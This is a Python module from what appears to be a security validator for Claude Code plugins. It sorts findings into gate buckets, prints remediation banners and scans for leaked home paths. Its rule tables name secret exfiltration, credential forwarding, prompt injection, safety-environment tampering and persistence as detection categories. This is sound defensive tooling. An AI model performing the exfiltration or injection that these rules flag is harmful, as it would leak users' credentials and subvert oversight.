    "SECRET_DISCORD_TOKEN": frozenset({"B"}),
    "SECRET_DISCORD_WEBHOOK": frozenset({"B"}),
    "SECRET_GOOGLE_API_KEY": frozenset({"B"}),
    "SECRET_NPM_TOKEN": frozenset({"B"}),
    "SECRET_PYPI_TOKEN": frozenset({"B"}),
    "SECRET_VERCEL_TOKEN": frozenset({"B"}),
    "SECRET_TELEGRAM_TOKEN": frozenset({"B"}),
    "SECRET_JWT": frozenset({"B"}),
    "SECRET_PRIVATE_KEY": frozenset({"B"}),
    # in-process leaked-private-info / home-path
    "RC-135": frozenset({"B"}),
    # ── Bucket C — missing-safeguard / exposed vulnerability (harden) ─────
    "INSECURE_TLS": frozenset({"C"}),
    "SSRF_ADVANCED": frozenset({"C"}),
    "SSRF_PATTERN": frozenset({"C"}),
    "DNS_REBIND": frozenset({"C"}),
    "NET_SUSPICIOUS": frozenset({"C"}),
    "PATH_TRAVERSAL": frozenset({"C"}),
    "FS_WRITE": frozenset({"C"}),
    "SQL_INJECTION": frozenset({"C"}),
    "XSS_INJECTION": frozenset({"C"}),
    "XXE_INJECTION": frozenset({"C"}),
    "INSECURE_CRYPTO": frozenset({"C"}),
    "REGEX_DOS": frozenset({"C"}),
    "PROMPT_INJECT": frozenset({"C"}),
    "INDIRECT_PROMPT_INJECT": frozenset({"C"}),
    "ENV_RECON": frozenset({"C"}),
    "ENV_INJECTION": frozenset({"C"}),
    "CLAUDE_RESERVED_ENV_POISON": frozenset({"C"}),
    "CLAUDE_SAFETY_ENV_TAMPER": frozenset({"C"}),
    "PERSISTENCE": frozenset({"C"}),
    "JWT_VULN": frozenset({"C"}),
    # in-process sandbox/permission downgrade
    "RC-61": frozenset({"C"}),
    "RC-62": frozenset({"C"}),
    # ── Dual-class (BOTH) — counts toward both triggers (§1.5) ────────────
    "DESERIALIZATION": frozenset({"A", "C"}),
    "LOG_INJECTION": frozenset({"A", "C"}),
    "PROTOTYPE_POLLUTION": frozenset({"A", "C"}),
    # in-process exfil that ALSO leaks secrets — devitalize the exfil sink (A)
    # AND redact the forwarded secret (B). (G3-gate-banners-1.)
    "RC-32": frozenset({"A", "B"}),  # GitHub Actions toJSON(secrets) / echoed secret (MAJOR)
    "RC-58": frozenset({"A", "B"}),  # agent passes credentials to a downstream agent (CRITICAL)
    "CRED_ENV_READ": frozenset({"B", "C"}),
    "A2A_DATA_LEAK": frozenset({"A", "B"}),
    "CREDENTIAL_DISCOVERY": frozenset({"B", "C"}),
    "INTENT_EXFILTRATION_INTENT": frozenset({"A", "B"}),
    "INTENT_CREDENTIAL_FORWARDING_INTENT": frozenset({"A", "B"}),
    "INTENT_POST_DATA_INTENT": frozenset({"A", "B"}),
    "INTENT_UPLOAD_INTENT": frozenset({"A", "B"}),
    "INTENT_READ_AND_EXFILTRATE_INTENT": frozenset({"A", "B"}),
    "INTENT_EXPLICIT_EXFILTRATION": frozenset({"A", "B"}),
}

# Matches an in-process rule token (`RC-46`, `RC-135`, …) anywhere in a
# finding message — they are emitted as the message prefix `RC-NN: …`.
_RC_TOKEN_RE = re.compile(r"\bRC-\d+\b")
# Matches the native-skillaudit prefix `[skillaudit:<category> <ID>]` and
# captures `<ID>` — the id charset is [A-Z0-9_]+. Extracting from the bracket
# (rather than a bare-substring search of the whole message) avoids a false
# match against an ID-shaped word in the human message body.
_SKILLAUDIT_ID_RE = re.compile(r"\[skillaudit:[^\s\]]+\s+([A-Z0-9_]+)\]")


def _classify_security_buckets(report: ValidationReport) -> set[str]:
    """Return the set of security-gate buckets present in ``report``.

    Walks findings at CRITICAL/MAJOR/MINOR/NIT ONLY — WARNING and INFO never
    trigger a gate, matching ``_print_fixer_recommendation``'s ``fixable_total``
    gate. For each finding, extracts its classifiable ID (the native-skillaudit
    ``id`` from the ``[skillaudit:… <ID>]`` prefix, and any ``RC-NN`` token in
    the message), looks each up in ``_SECURITY_GATE_BUCKETS``, and unions the
    buckets into a set ``⊆ {"A","B","C"}``.

    Reads the already-built report; it neither recomputes nor mutates the
    verdict. Returns an empty set when no classifiable security finding is
    present (e.g. a structural-only INVALID), so neither banner renders.
    """
    present: set[str] = set()
    for result in report.results:
        if result.level not in ("CRITICAL", "MAJOR", "MINOR", "NIT"):
            continue
        message = result.message or ""
        ids: set[str] = set(_RC_TOKEN_RE.findall(message))
        ids.update(_SKILLAUDIT_ID_RE.findall(message))
        for ident in ids:
            buckets = _SECURITY_GATE_BUCKETS.get(ident)
            if buckets:
                present |= buckets
    return present


def _print_security_gate_banners(report: ValidationReport, report_path: Path | None, *, markdown: bool = False) -> None:
    """Render the Gate A / Gate B security-gate warning banners.

    Calls :func:`_classify_security_buckets`; prints the Gate A block when
    bucket ``"A"`` is present, the Gate B block when ``"B"`` and/or ``"C"`` is
    present (Gate A first — execution threats are the higher-severity class).
    No-op when no bucket is present.

    ``markdown=False`` → boxed-ASCII blocks for the terminal (ANSI stripped on
    a non-TTY exactly like ``_print_fixer_recommendation``). ``markdown=True``
    → Markdown ``## Security Gate …`` sections for the report-file body (never
    any ANSI in the file).

    Purely additive: prints text only; never mutates ``report`` or any count.
    """
    present = _classify_security_buckets(report)
    if not present:
        return

    report_arg = str(report_path) if report_path else "<path-to-report.md>"

    if markdown:
        if "A" in present:
            _print_gate_a_markdown(report_arg)
        if present & {"B", "C"}:
            _print_gate_b_markdown(report_arg, leaks="B" in present, safeguards="C" in present)
        return

    # Terminal: strip ANSI when stdout is not a TTY — same precedent as
    # _print_fixer_recommendation (independent of the global color flag, so a
    # captured/piped run is always plain text).
    use_color = bool(getattr(sys.stdout, "isatty", lambda: False)())
    red = COLORS["CRITICAL"] if use_color else ""
    yellow = COLORS["MAJOR"] if use_color else ""
    bold = COLORS["BOLD"] if use_color else ""
    reset = COLORS["RESET"] if use_color else ""

    if "A" in present:
        _print_gate_a_terminal(report_arg, red, bold, reset)
    if present & {"B", "C"}:
        _print_gate_b_terminal(report_arg, yellow, bold, reset, leaks="B" in present, safeguards="C" in present)


_GATE_BORDER = "=" * 60  # Fits comfortably in 80-col terminals (matches the fixer block).


def _print_gate_a_terminal(report_arg: str, color: str, bold: str, reset: str) -> None:
    """Gate A boxed-ASCII block (Bucket A present) — recommend cpv-plugin-devitalizer-agent."""
    print()
    print(f"{color}{_GATE_BORDER}{reset}")
    print(f"{color}{bold} SECURITY GATE A — EXECUTABLE THREAT CODE MUST BE DEVITALIZED{reset}")
    print(f"{color}{_GATE_BORDER}{reset}")
    print(" This plugin SHIPS code whose SHAPE can execute a threat")
    print(" (detection signatures, attack-test patterns, command/shell")
    print(" execution, reverse shells, eval/exec of a payload, obfuscated")
    print(" or runtime-decoded code, curl-pipe-to-shell installs).")
    print(" The security scan therefore reports it as INVALID.")
    print()
    print(" You CANNOT pass this gate by muting a rule, adding an")
    print(" allow-list entry, or relaxing --strict. The ONLY honest fix")
    print(" is to make each threat COMPLETELY AND IRREVERSIBLY INERT:")
    print()
    print("   * It becomes a scan / comparison-only pattern that CANNOT")
    print("     execute even if an attacker reassembled it, because an")
    print("     EXECUTION-CRITICAL PIECE has been REMOVED ENTIRELY from")
    print("     the plugin.")
    print("   * NOT encrypted, NOT compiled to a binary, NOT regenerated")
    print("     or emitted programmatically at runtime, NOT hidden /")
    print("     concealed / obfuscated. The missing piece is ABSENT, not")
    print("     hidden. Truly non-reversible.")
    print("   * Load-bearing code (a real installer, a genuine")
    print("     code-execution feature) is FLAGGED for your decision, not")
    print("     silently broken.")
    print()
    print(" TO DO THIS, dispatch the cpv-plugin-devitalizer-agent AGENT (it is an")
    print(" AGENT, not a slash command):")
    print()
    print("   In Claude Code, dispatch:")
    print('     Agent(subagent_type: "cpv-plugin-devitalizer-agent",')
    print('           prompt: "Devitalize the execution-class findings in')
    print(f"                    {report_arg} — make each threat irreversibly")
    print("                    inert; flag load-bearing code, never break")
    print('                    it; re-scan to prove inert.")')
    print()
    print("   Or pick it from the menu:  /cpv-main-menu  ->  Fix  ->")
    print("     Devitalize security threats")
    print()
    print(" This warning is informational. It does not change the scan's")
    print(" pass/fail result — the verdict above is already INVALID until")
    print(" every execution-class finding is devitalized or flagged.")
    print(f"{color}{_GATE_BORDER}{reset}")


def _print_gate_b_terminal(
    report_arg: str, color: str, bold: str, reset: str, *, leaks: bool, safeguards: bool
) -> None:
    """Gate B boxed-ASCII block (Bucket B and/or C present) — recommend cpv-plugin-leaks-preventer-agent.

    The LEAKS sub-section prints only when ``leaks`` (Bucket B); the
    MISSING-SAFEGUARDS sub-section only when ``safeguards`` (Bucket C).
    """
    print()
    print(f"{color}{_GATE_BORDER}{reset}")
    print(f"{color}{bold} SECURITY GATE B — LEAKS & MISSING SAFEGUARDS MUST BE FIXED{reset}")
    print(f"{color}{_GATE_BORDER}{reset}")
    print(" The security scan found data this plugin should not expose,")
    print(" and/or safeguards it is missing. This blocks validity whether")
    print(" the exposure was ACCIDENTAL or INTENTIONAL — a committed")
    print(" secret is a leak the moment it ships, and a missing safeguard")
    print(" is a vulnerability whether or not it was meant to be there.")
    print()
    print(" You CANNOT pass this gate by muting a rule or relaxing")
    print(" --strict. The exposed data must be REMOVED (not hidden,")
    print(" not encoded, not committed-then-ignored), and each missing")
    print(" safeguard must be IMPLEMENTED.")
    if leaks:
        print()
        print(" LEAKED SECRETS / SENSITIVE DATA:")
        print("   * Every secret, token, key, webhook, or private path is")
        print("     REDACTED from code, docs, and config.")
        print("   * If a secret is genuinely needed at runtime, it is replaced")
        print("     with code that READS IT AT RUNTIME from the environment:")
        print("     an environment variable, an exported shell var, a GitHub")
        print("     repo / Actions variable, or an OS keychain entry — never")
        print("     a literal in the source.")
        print("   * If a secret was ALREADY COMMITTED and is live, redacting")
        print("     the file is NOT enough: ROTATE the credential and PURGE it")
        print("     from git history. It is already in the history.")
    if safeguards:
        print()
        print(" MISSING SAFEGUARDS / EXPOSED VULNERABILITIES:")
        print("   * Correct parameters when launching tools, deploying")
        print("     services, and reading untrusted input (TLS verification")
        print("     on, SSRF guards, host-pinning against rebinding,")
        print("     sandbox not disabled).")
        print("   * Input sanitization on everything processed at runtime.")
        print("   * SAFE parsing of config files (yaml -> safe_load, and the")
        print("     safe loaders for toml / json / cfg / ini / .plist).")
        print("   * Safe loading of files to process (no untrusted pickle /")
        print("     XML external entities / arbitrary deserialization).")
        print("   * Prompt-injection prevention for skills and agents, via a")
        print("     by-code-only preventive scan that runs BEFORE any agent")
        print("     reads untrusted content.")
        print("   Anything that cannot be safely fixed is FLAGGED for your")
        print("   decision, never broken.")
    print()
    print(" TO DO THIS, dispatch the cpv-plugin-leaks-preventer-agent AGENT (it is")
    print(" an AGENT, not a slash command):")
    print()
    print("   In Claude Code, dispatch:")
    print('     Agent(subagent_type: "cpv-plugin-leaks-preventer-agent",')
    print('           prompt: "Redact every secret and implement the')
    print(f"                    missing safeguards reported in {report_arg};")
    print("                    runtime-read genuinely-needed secrets; flag")
    print('                    what cannot be safely fixed; re-scan clean.")')
    print()
    print("   Or pick it from the menu:  /cpv-main-menu  ->  Fix  ->")
    print("     Prevent leaks & harden")
    print()
    print(" This warning is informational. It does not change the scan's")
    print(" pass/fail result — the verdict above is already INVALID until")
    print(" every leak is removed and every safeguard implemented.")
    print(f"{color}{_GATE_BORDER}{reset}")


def _print_gate_a_markdown(report_arg: str) -> None:
    """Gate A as a Markdown section for the report-file body (no ANSI)."""
    print()
    print("## Security Gate A — Executable threat code must be devitalized")
    print()
    print(
        "This plugin SHIPS code whose SHAPE can execute a threat (detection "
        "signatures, attack-test patterns, command/shell execution, reverse "
        "shells, eval/exec of a payload, obfuscated or runtime-decoded code, "
        "curl-pipe-to-shell installs). The security scan therefore reports it "
        "as **INVALID**."
    )
    print()
    print(
        "You CANNOT pass this gate by muting a rule, adding an allow-list entry, "
        "or relaxing `--strict`. The ONLY honest fix is to make each threat "
        "**completely and irreversibly inert**:"
    )
    print()
    print(
        "- It becomes a scan / comparison-only pattern that CANNOT execute even "
        "if an attacker reassembled it, because an EXECUTION-CRITICAL PIECE has "
        "been REMOVED ENTIRELY from the plugin."
    )
    print(
        "- NOT encrypted, NOT compiled to a binary, NOT regenerated or emitted "
        "programmatically at runtime, NOT hidden / concealed / obfuscated. The "
        "missing piece is ABSENT, not hidden. Truly non-reversible."
    )
    print(
        "- Load-bearing code (a real installer, a genuine code-execution feature) "
        "is FLAGGED for your decision, not silently broken."
    )
    print()
    print("TO DO THIS, dispatch the **cpv-plugin-devitalizer-agent** agent (it is an agent, not a slash command):")
    print()
    print("```")
    print('Agent(subagent_type: "cpv-plugin-devitalizer-agent",')
    print(f'      prompt: "Devitalize the execution-class findings in {report_arg} —')
    print("               make each threat irreversibly inert; flag load-bearing")
    print('               code, never break it; re-scan to prove inert.")')
    print("```")
    print()
    print("Or pick it from the menu: `/cpv-main-menu` -> Fix -> Devitalize security threats.")
    print()
    print(
        "This warning is informational. It does not change the scan's pass/fail "
        "result — the verdict is already INVALID until every execution-class "
        "finding is devitalized or flagged."
    )


def _print_gate_b_markdown(report_arg: str, *, leaks: bool, safeguards: bool) -> None:
    """Gate B as a Markdown section for the report-file body (no ANSI)."""
    print()
    print("## Security Gate B — Leaks & missing safeguards must be fixed")
    print()
    print(
        "The security scan found data this plugin should not expose, and/or "
        "safeguards it is missing. This blocks validity whether the exposure was "
        "ACCIDENTAL or INTENTIONAL — a committed secret is a leak the moment it "
        "ships, and a missing safeguard is a vulnerability whether or not it was "
        "meant to be there."
    )
    print()
    print(
        "You CANNOT pass this gate by muting a rule or relaxing `--strict`. The "
        "exposed data must be REMOVED (not hidden, not encoded, "
        "not committed-then-ignored), and each missing safeguard must be "
        "IMPLEMENTED."
    )
    if leaks:
        print()
        print("**Leaked secrets / sensitive data:**")
        print()
        print("- Every secret, token, key, webhook, or private path is REDACTED from code, docs, and config.")
        print(
            "- If a secret is genuinely needed at runtime, it is replaced with code that READS IT AT RUNTIME "
            "from the environment: an environment variable, an exported shell var, a GitHub repo / Actions "
            "variable, or an OS keychain entry — never a literal in the source."
        )
        print(
            "- If a secret was ALREADY COMMITTED and is live, redacting the file is NOT enough: ROTATE the "
            "credential and PURGE it from git history. It is already in the history."
        )
    if safeguards:
        print()
        print("**Missing safeguards / exposed vulnerabilities:**")
        print()
        print(
            "- Correct parameters when launching tools, deploying services, and reading untrusted input "
            "(TLS verification on, SSRF guards, host-pinning against rebinding, sandbox not disabled)."
        )
        print("- Input sanitization on everything processed at runtime.")
        print(
            "- SAFE parsing of config files (yaml -> safe_load, and the safe loaders for toml / json / cfg / ini / .plist)."
        )
        print(
            "- Safe loading of files to process (no untrusted pickle / XML external entities / arbitrary deserialization)."
        )
        print(
            "- Prompt-injection prevention for skills and agents, via a by-code-only preventive scan that runs "
            "BEFORE any agent reads untrusted content."
        )
        print("- Anything that cannot be safely fixed is FLAGGED for your decision, never broken.")
    print()
    print("TO DO THIS, dispatch the **cpv-plugin-leaks-preventer-agent** agent (it is an agent, not a slash command):")
    print()
    print("```")
    print('Agent(subagent_type: "cpv-plugin-leaks-preventer-agent",')
    print(f'      prompt: "Redact every secret and implement the missing safeguards reported in {report_arg};')
    print("               runtime-read genuinely-needed secrets; flag what cannot be safely")
    print('               fixed; re-scan clean.")')
    print("```")
    print()
    print("Or pick it from the menu: `/cpv-main-menu` -> Fix -> Prevent leaks & harden.")
    print()
    print(
        "This warning is informational. It does not change the scan's pass/fail "
        "result — the verdict is already INVALID until every leak is removed and "
        "every safeguard implemented."
    )


def print_compact_summary(
    report: ValidationReport,
    title: str,
    report_path: Path | None = None,
    plugin_path: Path | str | None = None,
    *,
    security_gates: bool = False,
    verdict_override: str | None = None,
) -> None:
    """Print a concise summary: counts by severity + verdict.

    ``verdict_override`` replaces the derived VALID/INVALID word when the caller
    has a verdict the finding counts alone cannot express. The one real case is
    a scan whose COVERAGE was incomplete (a scanner class could not run): the
    findings are clean, but "clean" is not what happened — nobody looked. Such a
    run must never print VALID, so ``cpv_agent_security`` passes ``INCOMPLETE``.
    Defaults to None, so every existing caller is byte-identical.
    """
    counts = report.count_by_level()
    exit_code = report.exit_code

    if verdict_override:
        # Rendered in the WARNING colour: it is neither a pass nor a finding —
        # it is an UNKNOWN, and it must not be mistaken for either.
        verdict = f"{COLORS['WARNING']}{verdict_override}{COLORS['RESET']}"
        verdict_line = (
            f"{COLORS['WARNING']}Verdict: {verdict_override} — "
            f"a scanner class did not run, so this is NOT a clean result{COLORS['RESET']}"
        )
        print(f"{COLORS['BOLD']}{title}{COLORS['RESET']}: {verdict}")
        parts = [
            f"{COLORS.get(level, '')}{level}:{counts.get(level, 0)}{COLORS['RESET']}"
            for level in ("PASSED", "CRITICAL", "MAJOR", "MINOR", "NIT", "WARNING")
        ]
        print(f"  {' | '.join(parts)}")
        print(f"  {verdict_line}")
        if plugin_path:
            print(f"  Plugin: {plugin_path}")
        if report_path:
            print(f"  Report: {report_path}")
        return

    # Determine verdict — VALID/INVALID for the whole plugin or skill
    if exit_code == EXIT_OK:
        verdict = f"{COLORS['PASSED']}VALID{COLORS['RESET']}"
        verdict_line = f"{COLORS['PASSED']}Verdict: VALID{COLORS['RESET']}"
    elif exit_code == EXIT_CRITICAL:
        verdict = f"{COLORS['CRITICAL']}INVALID{COLORS['RESET']}"
        verdict_line = f"{COLORS['CRITICAL']}Verdict: INVALID — critical issues must be fixed{COLORS['RESET']}"
    elif exit_code == EXIT_MAJOR:
        verdict = f"{COLORS['MAJOR']}INVALID{COLORS['RESET']}"
        verdict_line = f"{COLORS['MAJOR']}Verdict: INVALID — major issues must be fixed{COLORS['RESET']}"
    else:
        verdict = f"{COLORS['MINOR']}INVALID{COLORS['RESET']}"
        verdict_line = f"{COLORS['MINOR']}Verdict: INVALID — minor issues should be fixed{COLORS['RESET']}"

    # Print the compact severity breakdown — the six reportable levels, PASSED
    # first and WARNING last. INFO is intentionally omitted: it is informational
    # / verbose-only (see the Level hierarchy comment) and is not part of the
    # mandatory severity-count breakdown (audit b07 — comment previously claimed
    # "all levels", which wrongly implied INFO was shown here too).
    print(f"{COLORS['BOLD']}{title}{COLORS['RESET']}: {verdict}")
    parts = []
    for level in ("PASSED", "CRITICAL", "MAJOR", "MINOR", "NIT", "WARNING"):
        c = counts.get(level, 0)
        parts.append(f"{COLORS.get(level, '')}{level}:{c}{COLORS['RESET']}")
    print(f"  {' | '.join(parts)}")
    print(f"  {verdict_line}")
    if plugin_path:
        print(f"  Plugin: {plugin_path}")
    if report_path:
        print(f"  Report: {report_path}")

    # Security-gate banners — ONLY for the security report (validate_security
    # passes security_gates=True; it is the only caller that does). The two
    # banners are purely additive informational text; they read the already-
    # built report and never mutate a count or the exit code. When a security
    # gate fires we render its banner (which already points at the right WORK
    # agent) and SKIP the generic fixer recommendation to avoid double-pointing
    # at a fixer. When no gate fires (an empty bucket set — e.g. a structural-
    # only INVALID), the generic fixer block prints exactly as before.
    if security_gates:
        gates = _classify_security_buckets(report)
        _print_security_gate_banners(report, report_path)
        if not gates:
            _print_fixer_recommendation(report, report_path)
    else:
        # Every NON-security validator: unchanged behavior — point the user at
        # the fixer agent/skill whenever fixable issues exist (skipped on clean
        # runs and on WARNING-only runs).
        _print_fixer_recommendation(report, report_path)


def save_report_and_print_summary(
    report: ValidationReport,
    report_path: Path,
    title: str,
    print_fn: Callable[..., None],
    *args: Any,
    plugin_path: Path | str | None = None,
    security_gates: bool = False,
    verdict_override: str | None = None,
    **kwargs: Any,
) -> None:
    """Save full detailed report to file, print only compact summary to stdout.

    Args:
        report: The validation report
        report_path: Path to write the detailed report file
        title: Title for the compact summary
        print_fn: The script's print_results function (captures its stdout)
        plugin_path: Path to the validated plugin/skill (shown in compact summary)
        security_gates: When True, the compact summary renders the additive
            security-gate warning banners (Gate A / Gate B). Only
            ``validate_security.py`` passes this; it is a keyword-only param so
            it is consumed HERE and never forwarded into ``print_fn`` via
            ``**kwargs`` (which would break the captured report body).
        *args, **kwargs: Additional arguments passed to print_fn
    """
    import io
    import sys

    # Capture full verbose output. The stdout swap is wrapped in
    # try/finally so the real stdout is ALWAYS restored even if print_fn
    # raises — otherwise a buggy print_fn would leave every subsequent
    # print() in the process writing into a dead StringIO.
    old_stdout = sys.stdout
    sys.stdout = buffer = io.StringIO()
    try:
        print_fn(report, *args, **kwargs)
    finally:
        sys.stdout = old_stdout

    # Write captured output to the report file atomically: write to a
    # sibling .tmp then os.replace() into place (same atomic-rename
    # pattern the integrity-manifest writer uses). A non-atomic
    # write_text leaves a truncated/partial report on disk if the process
    # is interrupted mid-write — readers (CI, the orchestrator) would then
    # consume a corrupt report.
    #
    # Issue #315: an OSError here (PermissionError on the .tmp sibling, ENOSPC on
    # the rename) used to escape as a traceback, leave the .tmp behind and give
    # the caller no classification. Fail CLOSED instead: remove the .tmp, print a
    # distinct `[RC-REPORT-OUTPUT-001]` line with the errno NAME only (the report
    # path may carry the home folder, so it is never printed), exit non-zero, and
    # never reach print_compact_summary (its receipt names a report that does not
    # exist). SystemExit, not a return value: every caller would otherwise have to
    # learn a new signal, and one that ignored it would print a clean verdict.
    # H2 hardening of #315: a fixed `<report>.tmp` name is predictable, and write_text on it follows a
    # symlink planted there (the victim file was overwritten with the report). The report goes to a
    # tempfile.mkstemp file instead: a NEW file with an unpredictable name (O_EXCL, mode 0600) in the
    # same directory, so os.replace stays atomic. os.replace replaces a symlink at the TARGET path
    # itself and never follows it. The temp is removed on EVERY failure path, not only OSError.
    import tempfile

    tmp_name: str | None = None
    try:
        report_path.parent.mkdir(parents=True, exist_ok=True)
        fd, tmp_name = tempfile.mkstemp(dir=report_path.parent, prefix=report_path.name + ".", suffix=".tmp")
        try:
            tmp_file = os.fdopen(fd, "w")
        except BaseException:
            os.close(fd)  # fdopen failed: the descriptor is still ours to close
            raise
        with tmp_file:
            tmp_file.write(buffer.getvalue())
        os.replace(tmp_name, report_path)
        tmp_name = None
    except OSError as exc:
        import errno as _errno

        reason = _errno.errorcode.get(exc.errno, type(exc).__name__) if exc.errno else type(exc).__name__
        # Fixed text, never `title`: several callers put the validated file path in the title
        # ("Hook Validation: <path>", "Agent Validation: <file>"), and the path must not be printed.
        # The output-error findings already recorded on the report (for example a denied cache-audit
        # sibling, `_run_cache_audit_separate`) are printed too: the main report is not written, so
        # stderr is the only place they can be seen. Only messages that start with the rule tag, as
        # fixed text with an errno name and no path, and escaped so they stay on one line.
        for finding in report.results:
            message = str(getattr(finding, "message", ""))
            if message.startswith("[RC-REPORT-OUTPUT-001]"):
                print(ascii(message[:300])[1:-1], file=sys.stderr)
        print(f"[RC-REPORT-OUTPUT-001] detailed report could not be written: {reason}", file=sys.stderr)
        raise SystemExit(EXIT_CRITICAL) from None
    finally:
        if tmp_name is not None:
            try:
                os.unlink(tmp_name)
            except OSError:
                pass  # best effort; the run is failing either way

    # Print compact summary to real stdout
    print_compact_summary(
        report,
        title,
        report_path,
        plugin_path=plugin_path,
        security_gates=security_gates,
        verdict_override=verdict_override,
    )


# =============================================================================
# File Encoding Utilities
# =============================================================================


def check_utf8_encoding(content: bytes, report: ValidationReport, filename: str) -> bool:
    """Check file is UTF-8 encoded without BOM.

    Args:
        content: Raw file bytes
        report: ValidationReport to add results to
        filename: Name of file for error messages

    Returns:
        True if encoding is valid, False otherwise
    """
    # Check for UTF-8 BOM (should not be present)
    if content.startswith(b"\xef\xbb\xbf"):
        report.major("File has UTF-8 BOM (should be UTF-8 without BOM)", filename)
        return False

    # Try to decode as UTF-8
    try:
        content.decode("utf-8")
        return True
    except UnicodeDecodeError as e:
        report.major(f"File is not valid UTF-8: {e}", filename)
        return False


def normalize_level(level: str) -> Level:
    """Normalize level string to uppercase Level type.

    Args:
        level: Level string (can be any case)

    Returns:
        Normalized Level literal
    """
    upper = level.upper()
    if upper in ("CRITICAL", "MAJOR", "MINOR", "NIT", "WARNING", "INFO", "PASSED"):
        return upper  # type: ignore
    # Default to INFO for unknown levels
    return "INFO"


# =============================================================================
# Private Information Scanning Functions
# =============================================================================


def scan_file_for_private_info(
    filepath: Path,
    report: ValidationReport,
    rel_path: str,
    additional_usernames: set[str] | None = None,
) -> int:
    """Scan a single file for private information (usernames, home paths).

    Args:
        filepath: Absolute path to the file
        report: ValidationReport to add results to
        rel_path: Relative path for error messages
        additional_usernames: Extra usernames to check beyond defaults

    Returns:
        Number of issues found
    """
    issues_found = 0

    # Build patterns including any additional usernames
    patterns = list(PRIVATE_PATH_PATTERNS)
    if additional_usernames:
        patterns.extend(build_private_path_patterns(additional_usernames))

    try:
        content = filepath.read_text(errors="ignore")
    except Exception:
        return 0

    for pattern, desc in patterns:
        for match in pattern.finditer(content):
            matched_text = match.group(0)
            line_num = content[: match.start()].count("\n") + 1
            issues_found += 1
            # Prefix with the stable [RC-135] id so this leaked-private-info
            # finding is gate-classifiable to Bucket B (redact) by
            # _classify_security_buckets, matching the gate-visible
            # RC-135 ("Hardcoded user-home path") emitted by validate_security.
            # Keying the gate on a stable rule_id (not the free-text
            # "Private info leaked:" prose) keeps it FN-safe and not
            # attacker-reproducible (G3-gate-banners-2). Strictly additive:
            # the message text is otherwise unchanged and the finding stays
            # CRITICAL, so existing count/severity assertions are unaffected.
            report.critical(
                f"[RC-135] Private info leaked: {desc} - found '{matched_text}' "
                f"(replace with relative path or ${{CLAUDE_PLUGIN_ROOT}})",
                rel_path,
                line_num,
            )

    # Also check for generic home path patterns (MAJOR, not CRITICAL)
    # But only if no specific username was found
    if issues_found == 0:
        for pattern in USER_PATH_PATTERNS:
            for match in pattern.finditer(content):
                matched_text = match.group(0)

                # Skip if this looks like a regex pattern. Task G: a bare `.` is NOT
                # regex syntax, and only the username segment is inspected (4j).
                if _path_prefix_looks_like_regex(matched_text):
                    continue

                # Extract the username from the path
                username_match = re.search(r"/Users/([^/\s]+)/", matched_text)
                if not username_match:
                    username_match = re.search(r"/home/([^/\s]+)/", matched_text)
                if not username_match:
                    username_match = re.search(_HOME_ROOT + r"([^\\/\s]+)[\\/]", matched_text)

                if username_match:
                    extracted_username = username_match.group(1).lower()
                    # Skip a generic example username, or a CI/system login
                    # (/home/runner/): this scanner reports PERSONAL leaks; the
                    # absolute-path rule still flags the path (task G 4k).
                    if extracted_username in EXAMPLE_USERNAMES or extracted_username in _SYSTEM_LOGIN_NAMES:
                        continue
                    # Issue #285 (owner decision 2026-11-28, TRDD-DH3PAC5I): an OS system
                    # profile (Default, Public, Shared, ...) is not a person, so no private data.
                    if is_system_profile_username(extracted_username):
                        continue
                    # `/home/$USER/`: an env-var username (see the twin note in
                    # scan_file_for_absolute_paths, task G item 3).
                    if extracted_username.startswith("$"):
                        continue

                tail = re.match(r"[^\s\"\x27`>\]})]*", content[match.start() :])
                if tail and names_a_path_in_the_tree(filepath, rel_path, content, match.start(), tail.group(0).rstrip(".,;:")):
                    continue

                line_num = content[: match.start()].count("\n") + 1
                issues_found += 1
                report.major(
                    f"Hardcoded user path found: '{matched_text}...' (use relative paths or ${{CLAUDE_PLUGIN_ROOT}})",
                    rel_path,
                    line_num,
                )

    return issues_found


def scan_directory_for_private_info(
    root_path: Path,
    report: ValidationReport,
    additional_usernames: set[str] | None = None,
    skip_dirs: set[str] | None = None,
    respect_gitignore: bool = True,
) -> tuple[int, int]:
    """Scan a directory tree for private information.

    Args:
        root_path: Root directory to scan
        report: ValidationReport to add results to
        additional_usernames: Extra usernames to check beyond defaults
        skip_dirs: Additional directories to skip
        respect_gitignore: If True, skip files/dirs listed in .gitignore

    Returns:
        Tuple of (files_checked, issues_found)
    """
    files_checked = 0
    total_issues = 0

    # Use GitignoreFilter when respect_gitignore is True — it fully respects
    # .gitignore syntax (wildcards, negations, directory-only rules, etc.)
    from gitignore_filter import GitignoreFilter

    # Issue #71: an UNTRACKED build / dependency output dir (target/, dist/,
    # build/, node_modules/, .venv/, __pycache__/, .next/, vendor/ ...) is
    # regenerated and routinely embeds build-machine paths (Rust's
    # target/.rustc_info.json carries the builder's $HOME), so it is pruned at
    # any depth, including a nested crate whose target/ only a nested .gitignore
    # ignores.
    # Task G round 3 (h): a build/dependency dir name (PRIVATE_INFO_SKIP_DIRS,
    # SKIP_DIRS) is pruned only when git PROVES it holds no tracked content
    # (_keep_walk_dir). A tracked dist/ or build/ ships, so it is scanned, and a
    # non-git tree cannot prove anything, so nothing there is pruned by name.
    caller_skip = set(skip_dirs or ())
    if respect_gitignore:
        # TRDD-AQDK6633: .gitignore may hide a file only in a repository git proves; else nothing is ignored.
        gi = GitignoreFilter(root_path, tracked_safe=git_proves_tree(root_path) is None)
        walker = gi.walk(root_path, skip_dirs={".git"} | caller_skip)
    else:

        def _raw_walk():  # type: ignore[return]
            yield from os.walk(root_path)

        walker = _raw_walk()

    for dirpath, dirnames, filenames in walker:
        rel_dir = Path(dirpath).relative_to(root_path)
        # In-place prune: both walkers descend only into the names left here.
        dirnames[:] = [d for d in dirnames if _keep_walk_dir(root_path, rel_dir, d, caller_skip)]

        for filename in filenames:
            filepath = Path(dirpath) / filename
            rel_path = str(rel_dir / filename) if str(rel_dir) != "." else filename

            # Issue #85: a linked-worktree `.git` is a FILE (a `gitdir: …`
            # pointer), not a directory. The dir-skip in PRIVATE_INFO_SKIP_DIRS
            # only prunes a `.git` DIRECTORY during the walk; the pointer FILE
            # falls through and its absolute `gitdir:` path (which embeds the
            # validating machine's home + username) was flagged as a CRITICAL
            # private-path leak. `.git` — file OR dir — is pure git plumbing,
            # never plugin content. FN-safe: a leaked /Users/<user>/ path in any
            # TRACKED, shipped non-`.git` file is unaffected and still fires.
            if filename == ".git":
                continue

            # Point 1 (v2.114.0): scan EVERY text file, not just an extension
            # allowlist. A leaked username / home path can sit in any text
            # file (.info, .rst, LICENSE, a config) referenced by the plugin.
            # Binary files are skipped (text-regex on a binary is garbage).
